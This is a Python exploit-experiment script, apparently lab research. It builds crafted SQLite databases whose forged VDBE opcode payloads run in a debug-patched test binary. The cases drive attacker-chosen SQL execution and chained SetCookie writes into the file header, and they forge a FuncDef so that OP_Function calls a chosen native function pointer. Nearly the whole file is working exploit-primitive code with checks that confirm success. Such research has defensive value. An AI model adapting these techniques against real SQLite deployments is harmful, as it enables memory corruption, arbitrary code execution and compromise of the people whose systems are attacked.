#!/usr/bin/env python3
"""exps.py - fce5d43893 bin-1024 payload experiments (lab only, Linux x86_64).

Builds a base with gen_pw.py, a 901-byte full-VdbeOp payload with mkprog.py,
runs the XZone lab binary (sim_dbg, built from agents/fts5-filter/build.sh +
dbg_patch.py) and reports.
"""
import os, struct, subprocess, sys
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gen_pw, mkprog

WORK = os.environ.get('WORK', '/tmp/fce5-aop')
SIM = os.path.join(WORK, 'sim_dbg')
LEAF = 0x5353a0  # nm sim_dbg : xz_fake_leaf (static buffer, -no-pie, lab only)


def bswap(v):
    return struct.unpack('<I', struct.pack('>I', v & 0xffffffff))[0]


def run_case(name, ops, sqlstr=None, env_extra=None):
    pay = mkprog.make_payload(ops)
    ok, est, out = mkprog.check_framing(pay)
    if not ok:
        for i, (a, b) in enumerate(zip(out, pay)):
            if a != b:
                print('  FRAMING DIVERGENCE at', i, hex(a), hex(b)); break
    db = os.path.join(WORK, name + '.db')
    outdb = os.path.join(WORK, 'o' + name + '.db')
    gen_pw.build(db, pay, 42, 1016, None)
    env = dict(os.environ, XZ_FAKE_FILE=os.path.join(WORK, 'sql.bin'))
    if env_extra: env.update(env_extra)
    if sqlstr is not None:
        open(os.path.join(WORK, 'sql.bin'), 'wb').write(sqlstr.encode() + b'\x00')
    else:
        open(os.path.join(WORK, 'sql.bin'), 'wb').write(b'\x00')
    p = subprocess.run([SIM, 'run', db, outdb], capture_output=True, text=True, env=env)
    line = (p.stdout.strip().splitlines() or ['(no stdout)'])[0]
    print('%-10s framing=%s rc=%d %s' % (name, ok, p.returncode, line))
    return outdb, p


def show_out(outdb, tables=('pwn', 'zz')):
    import sqlite3
    try:
        c = sqlite3.connect(outdb)
        c.execute('PRAGMA writable_schema=ON')
        print('  integrity:', c.execute('PRAGMA integrity_check').fetchone())
        for t in tables:
            try:
                print('  %s:' % t, c.execute('SELECT * FROM %s' % t).fetchall()[:6])
            except Exception as e:
                pass
        c.close()
    except Exception as e:
        print('  ERR open out:', e)


def case_halt():
    outdb, _ = run_case('halt', [mkprog.op('Halt')])
    show_out(outdb)


def case_result():
    ops = [mkprog.op('Integer', p1=0x1337, p2=1),
           mkprog.op('ResultRow', p1=1, p2=1),
           mkprog.op('Halt')]
    outdb, _ = run_case('result', ops)
    show_out(outdb)


def case_sqlexec():
    ops = [mkprog.op('SqlExec', p1=1, p4type=mkprog.P4_STATIC, p4=LEAF),
           mkprog.op('Halt')]
    outdb, _ = run_case('sqlexec', ops, 'SELECT 1')
    show_out(outdb)


def case_chain():
    # 19 SetCookie writes in 21 executed opcodes (slots 18..20 reached by Goto)
    # P2 values whose 4-byte big-endian write persists in the output page 1 and
    # keeps the VACUUM valid (measured: offsets 44,52,64,72,76,80,84,88).
    p2seq = [4, 7, 9, 10, 11, 12, 13, 2]
    ops = []
    vals = []
    for step in range(19):
        p2 = p2seq[step % len(p2seq)]
        val = 0xA1B20000 + step
        vals.append((p2, val))
        if step == 17:
            # slot 17 is the Goto; 17 writes were placed in slots 0..16, and
            # steps 17,18 go to slots 18,19; slot 20 = Halt
            ops.append(mkprog.op('Goto', p2=18))
        ops.append(mkprog.op('SetCookie', p1=2, p2=p2, p3=val))
    # ops = 17 writes + Goto + 2 writes = 20 entries -> slots 0..19; append Halt at slot 20
    assert len(ops) == 20, len(ops)
    ops.append(mkprog.op('Halt'))
    pay = mkprog.make_payload(ops)
    # sanity: slot 17 must be Goto(9)
    assert pay[17 * 40] == mkprog.OP['Goto'] and pay[18 * 40] == mkprog.OP['SetCookie']
    outdb, _ = run_case('chain', ops)
    show_out(outdb)
    data = open(outdb, 'rb').read(128)
    last = {}
    for p2, val in vals:
        last[p2] = val
    ok = True
    for p2, val in sorted(last.items()):
        off = 36 + 4 * p2
        got = data[off:off + 4]
        exp = struct.pack('>I', val)
        print('  offset %3d (P2=%d): got %s expected %s %s' %
              (off, p2, got.hex(), exp.hex(), 'OK' if got == exp else 'DIFF'))
        ok = ok and (got == exp)
    print('  chain result:', 'ALL WRITES PRESENT' if ok else 'MISMATCH')


def _sym(binary, sym):
    out = subprocess.run(['nm', binary], capture_output=True, text=True).stdout
    for line in out.splitlines():
        parts = line.split()
        if len(parts) == 3 and parts[2] == sym:
            return int(parts[0], 16)
    raise SystemExit('symbol %s not found in %s' % (sym, binary))


def case_func():
    # OP_Function + forged sqlite3_context / FuncDef in the known lab buffer
    # (xz_fake_leaf) -> native call nb_native_probe(pCtx, argc, argv).
    simfc = os.path.join(WORK, 'sim_fc')
    leaf = _sym(simfc, 'xz_fake_leaf')
    probe = _sym(simfc, 'nb_native_probe')
    buf = bytearray(4096)
    struct.pack_into('<Q', buf, 8, leaf + 0x100)    # sqlite3_context.pFunc
    struct.pack_into('<H', buf, 42, 3)              # sqlite3_context.argc = 3
    struct.pack_into('<h', buf, 0x100, 3)           # FuncDef.nArg
    struct.pack_into('<Q', buf, 0x100 + 24, probe)  # FuncDef.xSFunc
    leafp = os.path.join(WORK, 'leaf_func.bin')
    open(leafp, 'wb').write(buf)
    ops = [mkprog.op('Integer', p1=0x4142, p2=1),
           mkprog.op('Integer', p1=0x4344, p2=2),
           mkprog.op('Integer', p1=0x4546, p2=3),
           mkprog.op('Function', p2=1, p3=4, p4type=-14, p4=leaf),
           mkprog.op('Halt')]
    pay = mkprog.make_payload(ops)
    ok, est, out = mkprog.check_framing(pay)
    db = os.path.join(WORK, 'func.db'); outdb = os.path.join(WORK, 'ofunc.db')
    gen_pw.build(db, pay, 42, 1016, None)
    p = subprocess.run([simfc, 'run', db, outdb], capture_output=True, text=True,
                       env=dict(os.environ, XZ_FAKE_FILE=leafp))
    line = (p.stdout.strip().splitlines() or ['(no stdout)'])[0]
    probes = [l for l in p.stderr.splitlines() if l.startswith('NBPROBE')]
    print('func       framing=%s rc=%d %s' % (ok, p.returncode, line))
    print('  xz_fake_leaf=%#x nb_native_probe=%#x' % (leaf, probe))
    for l in probes:
        print('  ' + l)
    show_out(outdb)


if __name__ == '__main__':
    which = sys.argv[1:] or ['halt']
    for w in which:
        globals()['case_' + w]()
